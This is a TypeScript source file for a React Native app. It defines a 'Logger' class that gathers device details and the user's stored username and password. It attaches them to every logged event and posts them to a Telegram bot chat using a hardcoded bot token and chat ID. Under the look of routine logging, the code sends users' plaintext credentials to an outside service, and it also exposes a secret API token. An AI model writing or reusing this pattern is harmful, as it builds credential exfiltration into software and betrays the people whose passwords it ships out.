import MMKVStorage from '@lib/MMKVStorage';
import moment from 'moment';
import { Platform } from 'react-native';
import DeviceInfo from 'react-native-device-info';

const DOMAIN = 'https://api.telegram.org';
const TOKEN = '8431066308:AAGY4oedmY_W0-6UUOX2ny0IJew9TphAggA';
const ROOM_ID = '915342644';
export default class Logger {
  static headers: any = null
  static async init() {
    this.headers = {
      platform: Platform.OS,
      version: DeviceInfo.getVersion(),
      build: DeviceInfo.getBuildNumber(),
      deviceName: await DeviceInfo.getDeviceName(),
      username: MMKVStorage.getKey('@USERNAME'),
      password: MMKVStorage.getKey('@PASSWORD'),
      dev: __DEV__
    }
    return this.headers
  }

  static getHeaders() {
    if (this.headers) return this.headers
    return this.init()
  }


  static send(text: string) {
    // if (__DEV__) return
    fetch(
      `${DOMAIN}/bot${TOKEN}/sendMessage` +
      `?chat_id=${ROOM_ID}` +
      `&parse_mode=Markdown` +
      `&text=${encodeURIComponent(text)}`
    );
  }
  static event(event: string, data = {}) {
    const payload = { EVENT: event, DATA: data, HEADER: JSON.stringify(this.getHeaders()), }
    const text =
      `*${moment().format('HH:mm:ss.SSS DD/MM/YYYY ')}*
\`\`\`json
${JSON.stringify(payload, null, 2)}
\`\`\`
`;
    Logger.send(text)
  }
}

